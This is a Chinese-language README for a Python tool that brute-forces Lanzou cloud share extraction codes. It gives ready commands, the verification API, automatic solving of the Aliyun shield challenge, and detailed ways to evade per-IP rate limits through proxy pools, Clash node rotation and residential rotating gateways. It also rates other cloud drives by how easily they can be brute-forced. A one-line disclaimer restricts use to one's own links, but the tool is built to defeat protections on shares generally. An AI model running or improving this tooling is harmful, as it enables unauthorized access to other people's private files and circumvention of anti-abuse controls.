# lanzou-guess — 蓝奏云分享提取码猜测工具

蓝奏云分享链接「提取码」的自动化猜测（找回）工具。纯 Python，只依赖 `requests`，可打包成单文件 exe。
附带一个配合 Clash / mihomo 使用的出口轮换器，以及其他网盘提取码校验接口的实测脚本。

> 用途：找回自己分享链接的提取码、对自己有权访问的分享做安全自测。请勿用于他人分享。

---

## 目录结构

```
lanzou-guess/
├─ src/
│  ├─ lanzou_brute.py    单链接猜提取码（核心）
│  ├─ lanzou_rot.py      配合 Clash 的出口轮换器 / 多出口并行
│  ├─ clash_pipe.py      访问 Clash API（HTTP 或 Windows 命名管道）
│  └─ baidu_brute.py     百度网盘同功能脚本（带图形验证码应答策略）
├─ probes/               其他网盘提取码校验接口的实测脚本（可单独运行复现）
├─ NETDISK_PROBE.md      其他网盘实测结果与接口说明
├─ README.md
└─ .gitignore
```

---

## 安装

- Python 3.8+（已实测 3.14）
- 依赖只有 `requests`

```bash
pip install requests
```

命令行运行：

```bash
python src/lanzou_brute.py --help
```

---

## 快速开始

```bash
# 4 位，字母+数字（a-z 0-9），16 线程，全局限速 30 次/秒
python src/lanzou_brute.py --url "https://wwapu.lanzn.com/iCO0c4hdk28f" ^
    --preset alnum --length 4 --threads 16 --rps 30

# 从 1 位到 6 位逐级往上跑，命中即停；--start 可以续跑
python src/lanzou_brute.py --url "https://wwp.lanzoup.com/iXXXXXXXX" ^
    --preset alnum --length-min 1 --length 6 --progressive ^
    --threads 64 --rps 150 --start 123456 --log run.log

# 多域名端点池：sign 跨域通用，每个镜像域单独限流，实测能快一个数量级
python src/lanzou_brute.py --url "..." --preset digits --length 5 ^
    --multi-endpoint --per-endpoint-rps 8 --threads 32

# 用代理池（一行一个 http://user:pass@host:port）
python src/lanzou_brute.py --url "..." --proxy-file proxies.txt --rps 0 --threads 32
```

命中时会打印 `[+] 命中! 提取码 = xxxx`（随后给出下载直链和文件名），退出码 0；整轮跑完没命中退出码 1；Ctrl+C 中断退出码 130。

---

## 工作原理

### 1. 蓝奏分享页有两种形态

**A. 新版（`wwp.lanzoup.com` 等，接口在 `apifile.woozooo.com`）**

页面里有一段 JS：

```js
$.ajax({ url: 'https://apifile.woozooo.com/ajaxfile.php?file=<ID>',
         data: { action: 'downprocess', sign: isngis, kd: 1, p: pwd } });
var isngis = '<base64 sign>';
```

脚本先 GET 分享页，解析出 `file` 参数和 `sign`（形如 base64 串），然后请求：

```
POST https://apifile.woozooo.com/ajaxfile.php?file=<ID>
表单: action=downprocess&sign=<sign>&kd=1&p=<提取码>
```

返回 JSON：

| 返回 | 含义 |
|---|---|
| `{"zt":1,"dom":"...","url":"...","inf":"<文件名>"}` | **命中** |
| `{"zt":0,"dom":"...","url":0,"inf":"密码错误"}` | 未命中，继续 |
| HTTP 409 / 正文 403 页面 | 该出口 IP 被限流（"访问异常"），需换出口或等冷却 |

**B. 老版（`ajaxm.php` + `<form>`）**：同样返回 `zt=1/0`，脚本自动识别。

### 2. 脚本替你处理的坑

- **acw_sc__v2 盾**：阿里云盾的 JS 挑战，脚本自动算 cookie 并重放，不用手工拷贝 Cookie。
- **sign 会过期**：实测有效期约 120–180 秒。`--sign-ttl`（默认 110 秒）到点自动重新取分享页换新 sign；`--min-refresh-gap`（默认 40 秒）防止并发刷新把分享页本身打限流。
- **401/409 风控**：通过全局令牌桶 `--rps` 限速；遇到风控自动进入指数退避（`--lock-sleep` 30/60/120… 秒），而不是把后面的码全部当"错"。
- **出口 IP 额度**：同一个 IP 大约打 30 个码就会被 409 拦。想更快只能换 IP —— 用 `--proxy-file` 代理池，或者用 `lanzou_rot.py` 让 Clash 切节点。
- **候选顺序**：`--preset` 决定了遍历顺序（`alnum` = a–z 再 0–9，按字典序逐位进位）。`--start N` 会跳过前 N 个候选，用来断点续跑。

---

## 参数说明（lanzou_brute.py）

### 目标

| 参数 | 默认 | 说明 |
|---|---|---|
| `--url` | 无 | 分享链接，如 `https://wwp.lanzoup.com/iXXXXXXXX`，必填（除非用 `--ajax`+`--sign`） |
| `--ajax` | 自动 | 直接指定校验接口地址 |
| `--sign` | 自动 | 直接指定 sign |
| `--referer` | 取 `--url` | 请求带 Referer |
| `--cookie` | 自动 | 手工 Cookie（需含 `acw_sc__v2`） |
| `--mirrors` | 内置 8 个镜像域 | 取页镜像域列表，逗号分隔，被限流自动轮转 |

### 候选空间

| 参数 | 默认 | 说明 |
|---|---|---|
| `--preset` | 无 | `alnum`=a-z0-9、`digits`=0-9、`lower`=a-z、`full`=a-z0-9-_（含 `-` `_`）；会覆盖 `--charset` |
| `--charset` | — | 自定义字符集，如 `abc123` |
| `--length` | 4 | 最大长度 |
| `--length-min` | 1 | 配合 `--progressive` 的最小长度 |
| `--progressive` | 关 | 从 `length-min` 逐级到 `length` |
| `--upper` | 关 | 字符集追加 A–Z |
| `--wordlist` | 无 | 字典文件，一行一个提取码（与预设二选一） |

### 性能与对抗

| 参数 | 默认 | 说明 |
|---|---|---|
| `--threads` | 4 | 并发线程数 |
| `--rps` | 2.0 | 全局每秒请求上限（0 = 不限，慎用） |
| `--delay` | 0 | 线程内每次请求的随机抖动上限（秒） |
| `--timeout` | 10 | 单次请求超时（秒） |
| `--proxy-file` | 无 | 代理池文件，一行一个 `http://user:pass@host:port` |
| `--lock-sleep` | 30 | 风控后的退避基数（秒），逐次翻倍 |
| `--start` | 0 | 跳过前 N 个候选（续跑用） |
| `--refresh-every` | 0 | 每 N 个候选额外刷新一次 sign（0 = 不按数量触发） |
| `--sign-ttl` | 110 | sign 保鲜阈值（秒） |
| `--min-refresh-gap` | 40 | 两次刷新取页的最小间隔（秒） |
| `--multi-endpoint` | 关 | 走多镜像 `/ajaxm.php` 端点池（sign 跨域通用） |
| `--endpoint-cooldown` | 90 | 某镜像端点被限流后的冷却秒数 |
| `--per-endpoint-rps` | 8.0 | 单个镜像端点的独立速率上限 |
| `--checkpoint` | 无 | 命中后把结果写 JSON 文件 |
| `--log` | 无 | 逐候选结果追加写日志 |
| `--verbose` | 关 | 打印每个候选的结果 |
| `--stagger` | 2.0 | 线程启动错峰上限（秒），防重启瞬间并发开火触发风控 |

---

## 出口轮换器（lanzou_rot.py）

蓝奏按出口 IP 限流（约 30 次后 409），单 IP 再怎么加线程上限也就 2.5–6 码/秒。想真正提速只能**多个出口 IP 同时打**。

`lanzou_rot.py` 的思路：开 K 个 worker，每个 worker 绑一个独立的 Clash listener（固定端口）→ 对应一个代理组 → 组里挑一个独立节点；节点池全局共享，保证同一时刻没有两个 worker 用同一个出口 IP。每个节点打满 `--node-quota`（默认 25）个码就自动换下一个节点。

### 前置条件

1. 本机跑着 Clash Verge / mihomo（Windows 走命名管道 `\\.\pipe\verge-mihomo-production-*`，Linux/macOS 设环境变量 `CLASH_API` 指向 HTTP 控制端口）。
2. Clash 配置里有多个**互相独立的出口代理组**（例如 `住宅入口`、`住宅入口-2`、`住宅入口-3`、`住宅入口-4`），每个组里挂一批节点。
3. 每个组在 `listeners` 里开一个固定端口的 mixed 监听（如 7899、7900、7901、7902），worker 通过 `http://127.0.0.1:<端口>` 走那个组。

示例 Clash 片段：

```yaml
listeners:
  - name: rot-1
    type: mixed
    port: 7899
    proxy: 住宅入口
  - name: rot-2
    type: mixed
    port: 7900
    proxy: 住宅入口-2
```

### 用法

```bash
python src/lanzou_rot.py --url "https://wwapu.lanzn.com/iCO0c4hdk28f" ^
    --preset alnum --length 4 --threads 4 --rps 20 ^
    --workers 4 --ports 7899,7900,7901,7902 ^
    --groups 住宅入口,住宅入口-2,住宅入口-3,住宅入口-4 ^
    --node-quota 25 --log run.log
```

额外参数：

| 参数 | 默认 | 说明 |
|---|---|---|
| `--groups` | `住宅入口` | 逗号分隔，每个 worker 一个代理组 |
| `--ports` | 7899 起 | 每个 worker 一个 listener 端口 |
| `--via-listener` | 0 | 单 worker 时只写端口即可 |
| `--workers` | 1 | worker 数量 |
| `--node-quota` | 25 | 每个节点最多打几个码（单 IP 实测额度约 30） |
| `--node-ptr` | `node_ptr` | 节点池下标指针文件，重启后接着上次的位置，避免又撞到已用完额度的节点 |
| `--no-restore` | 关 | 退出时不把 Clash 节点恢复到原样 |
| `--direct-proxy` | 无 | 换成"旋转代理网关"模式：如 `http://user:pass@gateway:port`，所有 worker 走同一个网关，由网关每次换出口 IP；给了它就不走 Clash 切节点 |

> 轮换网关（按流量计的住宅代理）用法：把网关地址给 `--direct-proxy`，workers 数量随便开 —— 出口 IP 由网关侧轮换，不再受 Clash 节点数限制。流量消耗约为「单次请求体积 × 候选总数」，跑大空间前先算一下账。

---

## 其他网盘

见 [NETDISK_PROBE.md](NETDISK_PROBE.md)。简要结论（2026-12-26 实测）：

| 网盘 | 能否自动跑 | 说明 |
|---|---|---|
| 夸克 | 能 | 20 次错码无限流无验证码 |
| 百度 | 能（风控更凶） | 20 次错码无验证码；跑久了会弹图形验证码，见 `src/baidu_brute.py` |
| 123 云盘 | 能 | 20 次错码无限流 |
| 阿里云盘 | 很难 | 每 IP 只给 2 次，第 3 次起 429 |
| 天翼云盘 | 不行 | 错 4 次后直接锁定该分享（`ShareAccessCodeFaildCountOver`） |
| 迅雷云盘 | 未验证 | 接口需要网页端设备参数，未跑通 |

`probes/` 里是当时用的探测脚本，可以直接 `python probes/probe_verify2.py` 复现。

---

## 打包 exe

```bash
pip install pyinstaller requests
pyinstaller --onefile --console --name lanzou_brute src/lanzou_brute.py
pyinstaller --onefile --console --name lanzou_rot  src/lanzou_rot.py
```

产物在 `dist/` 下（约 15 MB / 个）。`lanzou_rot.exe` 运行时需要 `lanzou_brute.py` 同目录或一起打包（`--paths src`），实际打包时把 `src` 加到 `--paths` 即可。

---

## 常见问题

**Q：一直 409 / 提示被限流？**
出口 IP 被蓝奏限流了。换 IP（`--proxy-file`、`lanzou_rot.py`），或停下等冷却。用 `--start` 续跑时不要从头再来，否则会把已测过的码再测一遍。

**Q：速度只有几码/秒？**
单出口上限约 2.5–6 码/秒。提速手段：多出口（`lanzou_rot.py` 或旋转网关）、`--multi-endpoint` 走多镜像域、加大 `--threads`/`--rps`（在出口额度内）。

**Q：`sign` 失效？**
脚本会自动按 `--sign-ttl` 重取。手工指定 `--sign` 时注意它只有 2–3 分钟有效期。

**Q：提取码可能是什么格式？**
蓝奏常见 4 位字母数字、也有 4–6 位的。可以先 `--preset alnum --length 4`，再往上 `--length 5`、`--length 6`（5 位 a-z0-9 共 6046 万，要算好时间）。

---

## 联系

有问题加 QQ：**2114003705**
